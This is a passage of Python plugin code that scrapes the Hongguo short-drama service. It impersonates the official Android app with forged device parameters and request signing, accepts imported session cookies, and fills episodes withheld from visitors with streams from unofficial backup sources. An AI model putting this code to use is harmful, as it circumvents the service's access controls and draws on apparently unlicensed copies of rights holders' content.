            if not isinstance(v, dict):
                continue
            vid = text(v.get("vod_id"))
            nm = text(v.get("vod_name"))
            if not vid or vid in seen or not nm:
                continue
            if _precise_norm(nm) != want and _mx_base(nm) != base:
                continue
            seen.add(vid)
            out.append(v)
        res["list"] = out
        res["limit"] = max(len(out), 1)
        if not out:
            res["msg"] = "暫無相關短劇"
        return res


# ================== 合并层：包装注入 ==================

class _MxNet(object):
    """给采集站/可可等纯 HTTP 调用提供统一的 get 接口，复用红果壳里的 UA。"""

    def http(self, url, opts=None):
        opts = opts or {}
        headers = dict(opts.get("headers") or {})
        headers.setdefault("User-Agent", _KK_UA)
        req = urllib.request.Request(url, headers=headers)
        try:
            resp = urllib.request.urlopen(req, timeout=opts.get("timeout", 15))
            return {"code": resp.status, "content": resp.read().decode("utf-8", "replace"),
                    "headers": dict(resp.headers)}
        except urllib.error.HTTPError as e:
            return {"code": e.code, "content": e.read().decode("utf-8", "replace"),
                    "headers": dict(e.headers or {})}
        except Exception as e:
            return {"error": str(e), "code": 0, "content": ""}


_MX_NET = _MxNet()


_MX_EPNUM_RE = re.compile(r"(\d+)")
# 补位集如果是备用源的长 base64 token, 不把 token 抄进每条线路(500 集以上的合集
# 会把详情包顶到 1MB+), 只放一个短跳板 token, 播放时再回池里取真 token。
_MX_JUMP_PREFIX = "hg-jump-v1:"
_MX_JUMP_POOLS = {}


def _mx_ep_no(name):
    """从「第12集」「12」这类集名里解析集号；解析不到返回 0。"""
    hit = _MX_EPNUM_RE.search(text(name))
    return int(hit.group(1)) if hit else 0


def _mx_fill_episodes(froms, urls, cap=0, key=""):
    """把备用源(河豚)里红果访客态没下发的集，补进各条红果线路。

    2026-12 起官网访客只下发前 3~5 集的 vid/token（seriesDetail 的
    accessible_episode_cnt 就是上限，vid_list 只有这么多条），红果线路到第 4 集
    就整条断掉，表现为「前 3 集能播、之后无法观看」。河豚线路本来就给全集，
    这里按集号把缺的集补进每条红果线路，播放时 playerContent 直接吐 m3u8 直链。
    只补「比现有最大集号更大」的缺集，避免把番外/花絮硬塞进正片。
    """
    names = [x for x in str(froms or "").split("$$$")]
    groups = str(urls or "").split("$$$")
    if len(groups) < len(names):
        groups.extend([""] * (len(names) - len(groups)))
    best = []
    for i, nm in enumerate(names):
        # 补位源：哪条备用线集数最多就用哪条（河豚 / 暴风 / 久久 / 新短剧都算）
        if not any(k in nm for k in _POOL_SRC):
            continue
        eps = [e for e in str(groups[i]).split("#") if e]
        if len(eps) > len(best):
            best = eps
    if not best:
        return froms, urls
    pool = {}
    for idx, ep in enumerate(best):
        spot = ep.rsplit("$", 1)
        # 备用源给的是 http 直链就原样补; 给的是加密 token(base64)也照补,
        # playerContent 里再交给河豚取流解析。
        if len(spot) < 2 or not text(spot[1]):
            continue
        no = _mx_ep_no(spot[0]) or (idx + 1)
        pool.setdefault(no, text(spot[1]))
    if not pool:
        return froms, urls
    for i, nm in enumerate(names):
        # 备用源线路本身不用补; 分季线路(「第一季·红果超清」「全季连播·…」)也不补:
        # 备用源的集号是整部剧连续编号, 补进去会把下一季的集错挂到这一季。
        if any(k in nm for k in _POOL_SRC) or "季" in nm:
            continue
        eps = [e for e in str(groups[i]).split("#") if e]
        if not eps or len(eps) >= len(pool):
            continue
        have = set()
        for ep in eps:
            have.add(_mx_ep_no(ep.split("$")[0]))
        top = max([_mx_ep_no(ep.split("$")[0]) for ep in eps] or [0])
        add = [no for no in sorted(pool)
               if no > top and no not in have and (not cap or no <= cap)]
        if not add:
            continue
        added = []
        need_pool = False
        for no in add:
            tok = pool[no]
            if key and len(tok) > 120 and not re.match(r"^https?://", tok, re.I):
                need_pool = True
                added.append("第%d集$%s%s:%d" % (no, _MX_JUMP_PREFIX, key, no))
            else:
                added.append("第%d集$%s" % (no, tok))
        if need_pool:
            _MX_JUMP_POOLS[key] = dict(pool)
            while len(_MX_JUMP_POOLS) > 8:
                _MX_JUMP_POOLS.pop(next(iter(_MX_JUMP_POOLS)))
        eps.extend(added)
        groups[i] = "#".join(eps)
    return froms, "$$$".join(groups)


def _mx_warm_first_episode(one, devid, iid):
    """首集预热：详情页阶段就把第一集(默认超清)的流会话建好。

    原来会话要等播放器发首条 Range 才建（签名取流 + 拉 moov 约 1s），用户点第一集
    时这段耗时全落在"加载中"上；提前建好后点播放直接出首块。失败静默，不影响详情。
    """
    try:
        if not (PREFER_LOCAL_STREAM and _aes_is_fast()):
            return
        groups = [g for g in str(one.get("vod_play_url") or "").split("$$$") if g]
        if not groups:
            return
        first = (groups[0].split("#") or [""])[0]
        tok = first.rsplit("$", 1)[-1] if "$" in first else first
        q, vid = _split_episode_token(tok)
        if not str(vid).isdigit():
            return
        if _start_stream_server() <= 0:
            return
        _prefetch_stream(vid, q if q in _QUALITY_LINE_NAME_TO_Q else "1080",
                         {_DID_KEY: text(devid), "install_id": text(iid)})
    except Exception:
        pass


def _mx_install():
    for _n in dir(_MergeMixin):
        if _n.startswith("_mx_"):
            setattr(Spider, _n, getattr(_MergeMixin, _n))

    _orig_init = Spider.init

    def init(self, extend=""):
        res = _orig_init(self, extend)
        try:
            if isinstance(extend, dict):
                q = extend
            elif isinstance(extend, str) and extend.strip().startswith("{"):
                q = json.loads(extend)
            else:
                q = {}
            ov = q.get("override")
            self._mx_override = ov if isinstance(ov, dict) else {}
            _mx3_init(q)
        except Exception:
            self._mx_override = {}
        self._mx_vid_index = getattr(self, "_mx_vid_index", {})
        return res

    Spider.init = init

    _orig_detail = Spider.detailContent

    def detailContent(self, ids):
        data = _orig_detail(self, ids)
        try:
            lst = data.get("list") or []
            if not lst:
                return data
            one = lst[0]
            title = text(one.get("vod_name"))
            sid = text(one.get("vod_id"))
            idx_map = getattr(self, "_mx_vid_index", None)
            if idx_map is None:
                idx_map = self._mx_vid_index = {}
            for grp in str(one.get("vod_play_url") or "").split("$$$"):
                for i, ep in enumerate(grp.split("#")):
                    if "$" not in ep:
                        continue
                    tok = ep.rsplit("$", 1)[-1]
                    v = tok.rsplit(":", 1)[-1] if ":" in tok else tok
                    if text(v).isdigit():
                        idx_map[text(v)] = {"name": title, "index": i + 1, "seriesId": sid}
            if title:
                # 线路表先建好：河豚没命中时 extra 为空，后面的备用线/补位也要能用
                froms = [x for x in str(one.get("vod_play_from") or "").split("$$$") if x]
                urls = str(one.get("vod_play_url") or "").split("$$$")
                while len(urls) < len(froms):
                    urls.append("")
                # 红果给出的总集数（「全76集」）：备用线有多版本同名剧时按它挑同集数版本
                _cap0 = _mx_ep_no(
                    (re.search(r"全\s*(\d+)\s*集", text(one.get("vod_remarks")))
                     or [None, ""])[1])
                extra = self._mx_extra_lines(title, _cap0)
                if extra:
                    tok_meta = getattr(self, "_mx_tok_meta", None)
                    if tok_meta is None:
                        tok_meta = self._mx_tok_meta = {}
                    for name, blob in extra:
                        if name in froms:
                            continue
                        froms.append(name)
                        urls.append(blob)
                        for _i, _ep in enumerate(str(blob).split("#")):
                            if "$" in _ep:
                                tok_meta[text(_ep.rsplit("$", 1)[-1])] = (title, _i + 1)
                    one["vod_play_from"] = "$$$".join(froms)
                    one["vod_play_url"] = "$$$".join(urls)
                # 久久 / 新短剧 / 4K河豚：三条备用线路整条挂在详情里，内容重复的去重
                try:
                    _seen_name = set(froms)
                    _by_src = {}
                    for _n, _u in _mx3_lines(title, _cap0):
                        _src = _n.split("·")[0]
                        _seen = _by_src.setdefault(_src, set())
                        # 同一源内去重；不同源内容相同也各留一条(用户点名的三条线)
                        if _n in _seen_name or _u in _seen:
                            continue
                        _seen.add(_u)
                        _seen_name.add(_n)
                        froms.append(_n)
                        urls.append(_u)
                    one["vod_play_from"] = "$$$".join(froms)
                    one["vod_play_url"] = "$$$".join(urls)
                except Exception:
                    pass
                # 访客态红果线路只有前几集: 用河豚全集把缺的集补回同一条线路,
                # 免得「前 3 集能播、第 4 集起整条线路消失」。
                try:
                    # episode_right_text 是「全76集」这种总数, 用它给补位封顶:
                    # 河豚若多挂了番外/花絮, 也不会被当成正片续在后面。
                    _cap = _mx_ep_no(
                        (re.search(r"全\s*(\d+)\s*集", text(one.get("vod_remarks")))
                         or [None, ""])[1])
                    _key = hashlib.md5(sid.encode("utf-8")).hexdigest()[:8] if sid else ""
                    one["vod_play_from"], one["vod_play_url"] = _mx_fill_episodes(
                        str(one.get("vod_play_from") or ""),
                        str(one.get("vod_play_url") or ""), _cap, _key)
                except Exception:
                    pass
                # 访客态只有 3 集时，5 条红果画质线内容完全一样：只留「红果超清」，
                # 高清/标准/流畅/极速不再重复显示（备用线照常显示）。
                try:
                    _fr = [x for x in str(one.get("vod_play_from") or "").split("$$$") if x]
                    _ur = str(one.get("vod_play_url") or "").split("$$$")
                    while len(_ur) < len(_fr):
                        _ur.append("")
                    _red = [i for i, n in enumerate(_fr) if n.startswith("红果")]
                    if _red:
                        _maxep = max(len([e for e in str(_ur[i]).split("#") if e]) for i in _red)
                        if _maxep <= 3:
                            _keep = [i for i in range(len(_fr)) if i not in _red[1:]]
                            one["vod_play_from"] = "$$$".join(_fr[i] for i in _keep)
                            one["vod_play_url"] = "$$$".join(_ur[i] for i in _keep)
                except Exception:
                    pass
                if sid and "[a=cr:" not in text(one.get("vod_remarks")):
                    old = text(one.get("vod_remarks"))
                    link = "[a=cr:" + json.dumps(
                        {"id": "rel/" + sid + "/" + title, "name": "相關短劇"},
                        ensure_ascii=False) + "/]相關短劇[/a]"
                    one["vod_remarks"] = (old + " " + link) if old else link
        except Exception:
            pass
        # 首集预热：详情返回前把第一集流会话建好，点播放时不再等签名+moov
        try:
            lst = data.get("list") or []
            if lst:
                _mx_warm_first_episode(lst[0], getattr(self, "devid", ""),
                                       getattr(self, "install_id", ""))
        except Exception:
            pass
        return data

    Spider.detailContent = detailContent

    _orig_play = Spider.playerContent

    def _mx_ok(out):
        url = text((out or {}).get("url"))
        if not url:
            return False
        if ".mp4" in url or ".m3u8" in url or "/hg.mp4" in url:
            return True
        # 壳代理地址(如 .../proxy?do=py&...&hg=cenc)本身不含 .mp4/.m3u8,
        # 但 parse=0 且带 url 即是可取流的结果(无 fast AES 的宿主走这条)
        try:
            return str((out or {}).get("parse", "")).strip() in ("0", "0.0")
        except Exception:
            return False

    def playerContent(self, flag, id, vipFlags=None):
        f = text(flag)
        vid = text(id)
        try:
            got = self._mx_override_play(vid)
        except Exception:
            got = None
        if got:
            return got
        # 集 token 本身就是 http 直链(补位的 m3u8/mp4)时直接交给播放器:
        # 旧逻辑只认纯数字 vid, 非数字一律回官网首页, 补位集点开就是「无法观看」。
        if re.match(r"^https?://", vid, re.I) and re.search(
                r"(?i)\.(?:m3u8|mp4|flv|mkv|ts|mov|mpd)(?:\?|#|$)", vid):
            return {"parse": 0, "jx": 0, "url": vid,
                    "header": {"User-Agent": MEDIA_UA}}
        # 长 token 的补位集走短跳板(hg-jump-v1:<key>:<集号>): 回池取真 token 再解析
        if vid.startswith(_MX_JUMP_PREFIX):
            try:
                _k, _no = vid[len(_MX_JUMP_PREFIX):].split(":", 1)
                _tok = (_MX_JUMP_POOLS.get(_k) or {}).get(int(_no))
            except Exception:
                _tok = None
            if _tok:
                try:
                    got = self._mx_ht_line(_tok)
                except Exception:
                    got = None
                if got and _mx_ok(got):
                    return got
        # 久久 / 新短剧：token 是网盘分享信息 JSON，交各自 play 解析
        _got3 = _mx3_play(f, vid)
        if _got3:
            return _got3
        # 补位集用的是备用源的加密 token(base64), 不是红果的 hg-episode 令牌:
        # 交给河豚取流解析, 成功就直接播, 失败再往下走红果原链路。
        if vid and not vid.isdigit() and EPISODE_PREFIX not in vid and "://" not in vid:
            try:
                got = self._mx_ht_line(vid)
            except Exception:
                got = None
            if got and _mx_ok(got):
                return got
        if "河豚" in f:
            try:
                got = self._mx_ht_line(vid)
            except Exception:
                got = None
            if not got:
                meta = (getattr(self, "_mx_tok_meta", {}) or {}).get(vid)
                if meta:
                    try:
                        got = self._mx_ht_by_title(meta[0], meta[1])
                    except Exception:
                        got = None
            if got:
                return got
            return {"parse": 0, "jx": 0, "msg": "河豚取流失敗：未取到播放地址"}
        out = None
        try:
            out = _orig_play(self, flag, id, vipFlags)
        except Exception as e:
            out = {"parse": 0, "jx": 0, "msg": str(e)}
        if _mx_ok(out):
            return out
        ent = (getattr(self, "_mx_vid_index", {}) or {}).get(vid) or {}
        title = text(ent.get("name"))
        index = ent.get("index") or 1
        if title:
            for fn in ("_mx_ht_by_title",):
                try:
                    alt = getattr(self, fn)(title, index)
                except Exception:
                    alt = None
                if alt and _mx_ok(alt):
                    return alt
        base_msg = text((out or {}).get("msg"))
        return {"parse": 0, "jx": 0,
                "msg": "本劇暫無可播線路：紅果取流失敗，河豚亦無同名或近似劇(%s)"
                       % (base_msg or "無")}

    Spider.playerContent = playerContent

    _orig_cat = Spider.categoryContent

    def categoryContent(self, tid, pg=1, filter=False, extend=None):
        if text(tid).startswith("rel/"):
            return self._mx_rel_content(tid, pg)
        return _orig_cat(self, tid, pg, filter, extend)

    Spider.categoryContent = categoryContent


_mx_install()


# ================== apk 版分类：找剧 / 真人剧 / 漫剧 / AI剧 + 帳號 / 歷史 ==================

_MX2_CLASS_IDS = ["find-drama", "real-drama", "comic-drama", "ai-drama"]
_MX2_CLASS_NAMES = ["找剧", "真人剧", "漫剧", "AI剧"]
_MX2_SCENES = ["default", "short_play", "comic_series", "ai_series"]
# 推荐流 tab（与 apk 版一致）：ai-drama 无对应 tab，仍走 landpage
_MX2_FEED_TABS = {"find-drama": 8, "real-drama": 38, "comic-drama": 32}
_MX2_PAGE = 18
_MX2_HISTORY_PAGE = 20
_MX2_API = "https://api5-normal-sinfonlinea.fqnovel.com"
_MX2_PANELS_RAW = _PANEL_SNAPSHOT = [["genre|全部体裁|short_play:真人剧,comic_series:漫剧,ai_series:AI剧","category_dim_theme|全部主题|cate_1021:现言,cate_1048:女性成长,cate_262:脑洞,cate_1020:奇幻,cate_1019:玄幻,cate_439:古言,cate_1038:战神,cate_246:宫斗,cate_1013:仙侠,cate_1047:权谋,cate_1180:种田,cate_1022:年代爱情,cate_303:喜剧,cate_165:悬疑,cate_297:青春,cate_1027:志怪,cate_1025:民国爱情,cate_751:灵异,cate_1235:家国情怀,cate_1136:法律,cate_1148:刑侦,cate_504:抗战,cate_1172:武侠,cate_1240:民国传奇,cate_302:动作,cate_1168:求生,cate_1092:科幻,cate_1219:恐怖,cate_1225:商战","category_dim_role|全部设定|cate_1051:打脸虐渣,cate_1207:大男主,cate_760:大女主,cate_266:马甲,cate_36:重生,cate_37:穿越,cate_19:系统,cate_265:先婚后爱,cate_862:家长里短,cate_1010:小人物,cate_475:破镜重圆,cate_20:神豪,cate_936:豪门,cate_1045:强者回归,cate_598:异能,cate_1007:传承觉醒,cate_1008:虐恋,cate_487:医生,cate_1049:强强联合,cate_1044:赘婿逆袭,cate_96:甜宠,cate_43:娱乐圈,cate_26:神医,cate_387:青梅竹马,cate_762:姐弟恋,cate_929:玄学,cate_616:追妻火葬场,cate_1293:业界精英,cate_477:一见钟情,cate_1291:福宝,cate_1287:捞偏门,cate_1042:反派主角,cate_428:萌宠,cate_1255:方言,cate_1200:双向救赎,cate_615:白月光,cate_831:灵魂互换,cate_380:病娇,cate_1191:暴富,cate_826:黑道,cate_582:丧尸,cate_375:特种兵","category_dim_epoch|全部背景|cate_757:现代,cate_1:都市,cate_11:乡村,cate_758:古代,cate_79:年代,cate_452:架空,cate_127:职场,cate_390:民国,cate_4:校园,cate_1153:宫廷,cate_1162:荒岛","sort|全部推荐|online_time:最新上架,hot_score:最高热度,hot_collect:最高收藏","gender|全部受众|1:男频,0:女频","online_time|全部时间|days_7:7天内上新,days_14:14天内上新,days_30:30天内上新,days_90:90天内上新"],["genre|全部体裁|short_play:真人剧,comic_series:漫剧,ai_series:AI剧","category_dim_theme|全部主题|cate_1051:打脸虐渣,cate_739:逆袭,cate_266:马甲,cate_1048:女性成长,cate_261:都市日常,cate_36:重生,cate_37:穿越,cate_19:系统,cate_1024:家庭伦理,cate_1040:亲情,cate_1041:奇幻脑洞,cate_1020:奇幻爱情,cate_466:闪婚,cate_1050:暗恋成真,cate_439:古风言情,cate_382:穿书,cate_475:破镜重圆,cate_1038:战神归来,cate_842:追妻,cate_3:现代言情,cate_1053:豪门恩怨,cate_598:异能,cate_1007:传承觉醒,cate_1013:玄幻仙侠,cate_1008:虐恋,cate_316:剧情,cate_1047:古风权谋,cate_1022:年代爱情,cate_1044:赘婿逆袭,cate_43:娱乐圈,cate_303:喜剧,cate_1043:无敌神医,cate_165:悬疑推理,cate_395:现言甜宠","category_dim_role|全部设定|cate_760:大女主,cate_28:萌宝,cate_1010:小人物,cate_20:神豪,cate_1045:强者回归,cate_844:真假千金,cate_1052:欢喜冤家,cate_1049:强强联合,cate_1046:天下无敌,cate_387:青梅竹马,cate_85:王妃,cate_378:女帝,cate_901:龙王,cate_84:皇后,cate_470:替身,cate_737:大叔,cate_94:团宠","category_dim_epoch|全部背景|cate_11:乡村,cate_127:职场,cate_390:民国,cate_4:校园,cate_273:历史古代,cate_308:古装","sort|全部推荐|online_time:最新上架,hot_score:最高热度,hot_collect:最高收藏","gender|全部受众|1:男频,0:女频","online_time|全部时间|days_7:7天内上新,days_14:14天内上新,days_30:30天内上新,days_90:90天内上新"],["genre|全部体裁|short_play:真人剧,comic_series:漫剧,ai_series:AI剧","category_dim_art_style|全部画风|cate_5415:3D,cate_5416:2D,cate_5417:表情包","category_dim_theme|全部主题|cate_316:剧情,cate_6:奇幻,cate_7:玄幻,cate_68:末世,cate_755:脑洞,cate_936:豪门,cate_1092:科幻,cate_1182:冒险","category_dim_role|全部设定|cate_739:逆袭,cate_756:反转,cate_37:穿越,cate_36:重生,cate_29:总裁,cate_19:系统,cate_43:娱乐圈,cate_598:异能","category_dim_epoch|全部背景|cate_11:乡村,cate_79:年代,cate_4:校园,cate_390:民国,cate_1:都市,cate_127:职场,cate_452:架空,cate_599:异界,cate_758:古代","sort|全部推荐|online_time:最新上架,hot_score:最高热度,hot_collect:最高收藏","gender|全部受众|1:男频,0:女频","creation_status|全部状态|creation_status_0:已完结,creation_status_1:连载中","online_time|全部时间|days_7:7天内上新,days_14:14天内上新,days_30:30天内上新,days_90:90天内上新"],["genre|全部体裁|short_play:真人剧,comic_series:漫剧,ai_series:AI剧","category_dim_theme|全部主题|cate_316:剧情,cate_6:奇幻,cate_7:玄幻,cate_68:末世,cate_755:脑洞,cate_936:豪门,cate_1092:科幻,cate_1182:冒险","category_dim_role|全部设定|cate_739:逆袭,cate_756:反转,cate_37:穿越,cate_36:重生,cate_29:总裁,cate_19:系统,cate_43:娱乐圈,cate_598:异能","category_dim_epoch|全部背景|cate_11:乡村,cate_79:年代,cate_4:校园,cate_390:民国,cate_1:都市,cate_127:职场,cate_452:架空,cate_599:异界,cate_758:古代","sort|全部推荐|online_time:最新上架,hot_score:最高热度,hot_collect:最高收藏","gender|全部受众|1:男频,0:女频","online_time|全部时间|days_7:7天内上新,days_14:14天内上新,days_30:30天内上新,days_90:90天内上新"]]


def _mx2_snapshot(rows):
    out = []
    for row in rows:
        P = row.split("|")
        x = P[1] if len(P) > 1 else ""
        name = x[2:] if x.startswith("全部") and len(x) > 2 else x
        value = [{"n": "全部", "v": ""}]
        for item in "|".join(P[2:]).split(","):
            c = item.find(":")
            if c > 0:
                value.append({"v": item[:c], "n": item[c + 1:]})
        out.append({"key": P[0], "name": name, "value": value})
    return out


_MX2_PANELS = [_mx2_snapshot(row) for row in _MX2_PANELS_RAW]


def _mx2_common(device_id, install_id):
    """与 apk 版公共参数保持一致，键顺序影响签名。"""
    return {
        "iid": str(install_id), "device_id": str(device_id), "ac": "wifi",
        "channel": "update_64", "aid": "8662", "app_name": "novelread",
        "version_code": "73732", "version_name": "7.3.7.32",
        "device_platform": "android", "os": "android", "ssmix": "a",
        "device_type": "25053RT47C", "device_brand": "Redmi", "language": "zh",
        "os_api": "36", "os_version": "16", "manifest_version_code": "73732",
        "resolution": "1280*2772", "dpi": "520", "update_version_code": "73732",
        "host_abi": "arm64-v8a", "dragon_device_type": "phone", "pv_player": "73732",
    }


def _mx2_num(v):
    try:
        return int(v)
    except Exception:
        return 0


class _Mx2Mixin(object):
    """apk 版分类引擎：面板来自静态快照，内容走 landpage / 推荐流。"""

    # ---------- 请求 ----------
    def _mx2_sig(self, path, params, payload=""):
        dev = _device_config({"device_id": self.device_id, "install_id": self.install_id})
        full = _mx2_common(self.device_id, self.install_id)
        full.update(params or {})
        hdr = {"Content-Type": "application/json; charset=UTF-8",
               "Accept": "application/json"}
        ck = text(getattr(self, "_mx2_cookie", ""))
        if ck:
            hdr["Cookie"] = ck
        tk = text(getattr(self, "_mx2_token", ""))
        if tk:
            hdr["X-Tt-Token"] = tk
        return _core_sixgod(_MX2_API + path, full, dev, payload, hdr)

    @staticmethod
    def _mx2_data(resp):
        """解 {code, data} 外壳；code 非 0 直接抛出，便于上层显示真实原因。"""
        if not isinstance(resp, dict):
            return {}
        code = resp.get("code")
        if code is not None and _mx2_num(code) != 0:
            raise RuntimeError("接口 code=%s %s" % (code, text(resp.get("message")) or ""))
        d = resp.get("data")
        if isinstance(d, dict):
            return d
        return resp if code is None else {}

    def _mx2_call(self, path, params, payload=None):
        headers, url = self._mx2_sig(path, params, payload if payload is not None else "")
        if payload is None:
            r = requests.get(url, headers=headers, timeout=20)
        else:
            body = json.dumps(payload, ensure_ascii=False, separators=(",", ":"))
            r = requests.post(url, headers=headers, data=body, timeout=20)
        return r.json()

    # ---------- 卡片转换 ----------
    def _mx2_img(self, u):
        return text(u)

    def _mx2_vod_from_series(self, J):
        if not isinstance(J, dict):
            return None
        sid = text(J.get("series_id"))
        if not re.match(r"^\d+$", sid):
            return None
        cnt = text(J.get("episode_cnt"))
        full = ("全" + cnt + "集") if cnt and cnt != "0" else ""
        right = text(J.get("episode_right_text"))
        remarks, year = right, ""
        if right and "集" not in right:
            year, remarks = right, full
        elif not right:
            remarks = full
        out = {"vod_id": sid,
               "vod_name": text(J.get("series_name") or J.get("series_title")) or "紅果短劇",
               "vod_pic": self._mx2_img(J.get("series_cover")),
               "vod_remarks": remarks,
               "style": {"type": "rect", "ratio": 0.75}}
        if year:
            out["vod_year"] = year
        return out

    def _mx2_vod_from_card(self, h):
        if not isinstance(h, dict):
            return None
        sid = text(h.get("series_id"))
        if not re.match(r"^\d+$", sid):
            return None
        subs = " · ".join(text(t.get("content")) for t in (h.get("sub_title_list") or [])
                          if isinstance(t, dict) and text(t.get("content")))
        cnt = h.get("episode_cnt")
        full = ("全" + str(cnt) + "集") if cnt and str(cnt) != "0" else ""
        out = {"vod_id": sid, "vod_name": text(h.get("title")) or "紅果短劇",
               "vod_pic": self._mx2_img(h.get("cover")),
               "vod_remarks": full or subs,
               "style": {"type": "rect", "ratio": 0.75}}
        if subs and full:
            out["vod_year"] = subs
        return out

    @staticmethod
    def _mx2_series_ref(h):
        if not isinstance(h, dict):
            return None
        return {"series_id": h.get("series_id"), "series_name": h.get("title"),
                "series_cover": h.get("cover"), "episode_cnt": h.get("episode_cnt"),
                "episode_right_text": h.get("rec_text")}

    def _mx2_cells(self, cells):
        out = []
        for cell in (cells or []):
            if not isinstance(cell, dict):
                continue
            vd = cell.get("video_data")
            if isinstance(vd, list) and vd:
                it = self._mx2_vod_from_series(self._mx2_series_ref(vd[0]))
                if it:
                    out.append(it)
        return out

    # ---------- 菜单 ----------
    def _mx2_menu(self):
        classes = [{"type_id": "account", "type_name": "帳號"},
                   {"type_id": "history", "type_name": "歷史"},
                   {"type_id": "find-drama", "type_name": "找剧"}]
        classes += [{"type_id": n, "type_name": _MX2_CLASS_NAMES[i + 1]}
                    for i, n in enumerate(_MX2_CLASS_IDS[1:])]
        filters = {}
        for i, tid in enumerate(_MX2_CLASS_IDS):
            filters[tid] = [{"key": w["key"], "name": w["name"], "init": "",
                             "value": w["value"]}
                            for w in _MX2_PANELS[i]
                            if i == 0 or w["key"] != "genre"]
        for c in classes:
            if c["type_id"] in filters:
                c["filters"] = filters[c["type_id"]]
        return classes, filters

    # ---------- 分类内容 ----------
    def _mx2_filters_of(self, idx, ext):
        ext = ext if isinstance(ext, dict) else {}
        scene = _MX2_SCENES[idx]
        filtered = {}
        picked = False
        for w in _MX2_PANELS[idx]:
            val = text(ext.get(w["key"]))
            if w["key"] == "genre" and idx > 0:
                filtered[w["key"]] = [scene]
            elif val and any(v["v"] == val for v in w["value"]):
                filtered[w["key"]] = [val]
                picked = True
                if w["key"] == "genre":
                    scene = val
            else:
                filtered[w["key"]] = []
        return scene, filtered, picked

    def _mx2_landpage(self, scene, filtered, offset, session):
        resp = self._mx2_call("/reading/distribution/category/landpage/v1/", {},
                              {"filter_ids": "", "req_scene": scene, "offset": offset,
                               "need_selector_panel": False, "limit": 18,
                               "select_items": filtered, "session_id": session or "",
                               "req_type": "only_content",
                               "client_req_type": 3 if offset == 0 else 2})
        if isinstance(resp, dict) and isinstance(resp.get("data"), dict):
            return resp["data"]
        return resp if isinstance(resp, dict) else {}

    def _mx2_category(self, tid, pg, ext):
        page = max(1, int(pg or 1)) if str(pg or "1").isdigit() else 1
        if tid == "account":
            return self._mx2_account(page)
        if tid == "history":
            return self._mx2_history(page)
        idx = _MX2_CLASS_IDS.index(tid) if tid in _MX2_CLASS_IDS else 0
        scene, filtered, picked = self._mx2_filters_of(idx, ext)
        tab = _MX2_FEED_TABS.get(tid)
        if tab is not None and not picked:
            # 未選篩選時走官方推薦流，和 apk 版行為一致；失敗再退回 landpage
            try:
                return self._mx2_feed_page(tab, page)
            except Exception:
                pass
        key = scene + "|" + json.dumps(filtered, ensure_ascii=False, sort_keys=True)
        state = getattr(self, "_mx2_state", None)
        if state is None:
            state = self._mx2_state = {}
        st = state.get(key)
        if not st or page == 1:
            st = {"pages": {1: {"offset": 0, "session": ""}}, "end": 0}
            if len(state) >= 8:
                state.pop(next(iter(state)))
            state[key] = st
        out = []
        bc = 1
        while bc <= page:
            if st.get("end") and page > st["end"]:
                return {"list": [], "page": page, "pagecount": st["end"], "limit": 18, "total": 0}
            bs = st["pages"].get(bc)
            if bs is None:
                return {"list": [], "page": page, "pagecount": page, "limit": 18, "total": 0,
                        "msg": _MX2_CLASS_NAMES[idx] + "載入失敗"}
            data = self._mx2_landpage(scene, filtered, bs["offset"], bs["session"])
            part = [self._mx2_vod_from_card(v) for v in (data.get("video_data") or [])]
            part = [x for x in part if x]
            nxt = _mx2_num(data.get("next_offset"))
            more = (data.get("has_more") is True or data.get("has_more") == 1) and part \
                and nxt > bs["offset"]
            sess = text(data.get("session_id")) or bs["session"]
            if more:
                st["pages"][bc + 1] = {"offset": nxt, "session": sess}
            else:
                st["end"] = bc
            out = part
            bc += 1
        return {"list": out, "page": page, "pagecount": page + 1 if not st.get("end") else page,
                "limit": max(len(out), 1), "total": 0}


    # ---------- 帳號與歷史 ----------
    def _mx2_logged(self):
        return bool(text(getattr(self, "_mx2_cookie", ""))
                    or text(getattr(self, "_mx2_token", "")))

    def _mx2_account(self, page):
        ck = text(getattr(self, "_mx2_cookie", ""))
        logged = self._mx2_logged()
        if logged:
            names = [t.split("=")[0].strip() for t in ck.split(";") if t.strip()]
            who = "已載入 %d 項登入憑證" % len(names) if ck else "已載入登入 token"
        else:
            who = "目前使用訪客身分"
        rows = [
            ("login", "簡訊登入", "外掛不支援圖形驗證碼，請改用匯入 Cookie"),
            ("status", "登入狀態", who),
            ("import", "匯入 Cookie", '在 ext 填 {"cookie": "sessionid=..."} 後重新載入'),
            ("logout", "登出", "清除本次載入的登入資訊"),
        ]
        lst = [] if page > 1 else [{
            "vod_id": "account/" + a, "vod_name": b, "vod_remarks": c,
            "action": a, "style": {"type": "list"},
        } for a, b, c in rows]
        return {"list": lst, "page": page, "pagecount": 1, "limit": len(lst), "total": 4}

    def _mx2_history(self, page):
        if not self._mx2_logged():
            lst = [{
                "vod_id": "account/import", "vod_name": "登入後查看觀看歷史",
                "vod_remarks": "在 ext 設定 cookie 後重新載入", "action": "import",
                "style": {"type": "rect", "ratio": 0.75},
            }] if page == 1 else []
            return {"list": lst, "page": page, "pagecount": 1, "limit": max(len(lst), 1),
                    "total": len(lst), "msg": "未登入，暫無觀看歷史"}
        try:
            data = self._mx2_data(self._mx2_call(
                "/reading/bookapi/read_history/list/v1/",
                {"book_type": 2, "offset": (page - 1) * _MX2_HISTORY_PAGE,
                 "limit": _MX2_HISTORY_PAGE, "full_field": "true",
                 "is_first_load": "true" if page == 1 else "false"}))
        except Exception as e:
            return {"list": [], "page": page, "pagecount": page, "limit": _MX2_HISTORY_PAGE,
                    "total": 0, "msg": str(e)}
        lst = []
        for b4 in (data.get("data_list") or []):
            if not isinstance(b4, dict):
                continue
            b5 = b4.get("video_data") if isinstance(b4.get("video_data"), dict) else {}
            bid = text(b4.get("book_id_str") or b4.get("book_id") or b5.get("series_id"))
            if not re.match(r"^\d+$", bid):
                continue
            cnt = text(b4.get("episode_cnt") or b5.get("episode_cnt"))
            idx = _mx2_num(b4.get("vid_index"))
            remarks = ("看到第" + str(idx) + "集") if idx > 0 else (
                ("全" + cnt + "集") if cnt and cnt != "0" else "")
            subs = " · ".join(text(x.get("content") if isinstance(x, dict) else x)
                              for x in (b4.get("sub_title_list") or []))
            subs = " · ".join([p for p in subs.split(" · ") if p])
            item = {
                "vod_id": bid,
                "vod_name": text(b4.get("book_name") or b5.get("title")
                                 or b5.get("series_name")) or "紅果短劇",
                "vod_pic": text(b4.get("thumb_url") or b5.get("cover")
                                or b5.get("series_cover") or ""),
                "vod_remarks": remarks,
                "style": {"type": "rect", "ratio": 0.75},
            }
            if subs:
                item["vod_year"] = subs
            lst.append(item)
        more = data.get("has_more") is True or _mx2_num(data.get("has_more")) == 1
